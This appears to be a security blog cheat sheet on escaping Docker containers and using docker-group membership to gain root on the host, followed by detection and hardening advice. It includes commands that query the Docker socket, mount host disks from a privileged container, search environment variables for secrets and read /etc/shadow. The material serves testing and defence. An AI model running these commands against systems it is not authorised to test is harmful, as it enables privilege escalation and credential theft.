---
lang: en
title: "Docker: from the container to the host"
date: 2026-12-27 16:30:00 +0100
categories: [Cloud Security, Containers]
tags: [docker, containers, linux, privilege-escalation]
description: "Know where you are, find the option that weakens the isolation, and understand why the docker group is worth root."
---

## When to use this

In two situations that must not be confused: you are **inside** a container and want to know whether you can get out, or you are **on the host** with an account that can use Docker.

## Quick commands

Where am I?

```bash
ls -la /.dockerenv /run/.containerenv 2>/dev/null
cat /proc/1/comm; hostname
grep -E ' / ' /proc/self/mountinfo
```

`/.dockerenv`, an `overlay` root and a process 1 that is not `systemd` or `init` indicate a container. Do not rely on `/proc/1/cgroup`: on recent systems, it no longer shows the word `docker`.

If you are inside, look for what weakens the isolation:

```bash
grep CapEff /proc/self/status
ls -la /var/run/docker.sock 2>/dev/null
grep -vE ' (proc|sysfs|tmpfs|devpts|mqueue|cgroup2?|overlay) ' /proc/mounts
ls /dev | wc -l
env | grep -iE 'pass|secret|token|key'
```

## How it works

A container is an ordinary process of the host, whose view is restricted. It has **the same kernel**. Being root inside is not being root on the host, as long as nothing has been opened.

| What I find | What it allows |
|---|---|
| the Docker socket | asking the host for a new container, with everything open |
| `--privileged` | access to the host's disks |
| a host folder mounted for writing | modifying it, for example a script run by root |
| `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE` | depending on the rest of the settings |
| secrets in the variables | going elsewhere, without getting out |
| nothing | the kernel, as a last resort |

### The socket

```bash
curl -s --unix-socket /var/run/docker.sock http://localhost/version
```

If the version is displayed, you are talking to the host's Docker, **which runs as root**. Requesting a container that mounts `/` is enough to read or modify everything.

This mount is often intentional: monitoring or deployment tools need it. In read-only mode, it does not protect more: "read only" applies to the socket file, not to requests.

### Privileged mode

All restrictions are lifted, and the host's disks are visible in `/dev`:

```bash
lsblk 2>/dev/null || cat /proc/partitions
mkdir -p /mnt/host && mount -o ro /dev/<PARTITION> /mnt/host && ls /mnt/host
```

Mount it read-only. The same disk, already in use by the host, can be damaged by a write.

`CapEff` helps to recognize this mode: `000001ffffffffff` means all capabilities, `00000000a80425fb` the default set.

### On the host: the docker group

```bash
id -nG
docker run --rm -v /:/host:ro alpine head -1 /host/etc/shadow
```

An account in this group can do what root does, without a password and without a line in the `sudo` logs. This is documented by Docker. Treat this group as an administrators' group.

## Common mistakes

- **Mounting `/` onto `/mnt` from inside a privileged container.** You get the container's root, not the host's. Go through the disk.
- **Launching a kernel exploit first.** It can bring down the host, and all the containers with it.
- **Believing that getting out is the goal.** A database password in a variable is often worth more.
- **Leaving the test container behind.** `--rm` removes it.

## Detection and mitigation

Review what is running:

```bash
docker ps -q | xargs docker inspect --format \
  '{% raw %}{{.Name}} privileged={{.HostConfig.Privileged}} caps={{.HostConfig.CapAdd}} net={{.HostConfig.NetworkMode}} mounts={{range .Mounts}}{{.Source}} {{end}}{% endraw %}'
```

- Never mount the socket in an application container. If a tool needs it, put a filtering proxy in between.
- Forbid `--privileged`. Remove all capabilities (`--cap-drop ALL`), then add the necessary ones.
- Run as a non-root user, with `--security-opt no-new-privileges` and a read-only file system.
- Use Docker in *rootless* mode or user namespaces, so that root in the container is nobody outside.
- Do not store a secret in an image or a variable. An image keeps its deleted layers.
- Alert on a container launched with `/` mounted or in privileged mode.

## References

- [Docker: security](https://docs.docker.com/engine/security/)
- [OWASP: Docker Security](https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html)
- [MITRE ATT&CK T1611: Escape to Host](https://attack.mitre.org/techniques/T1611/)
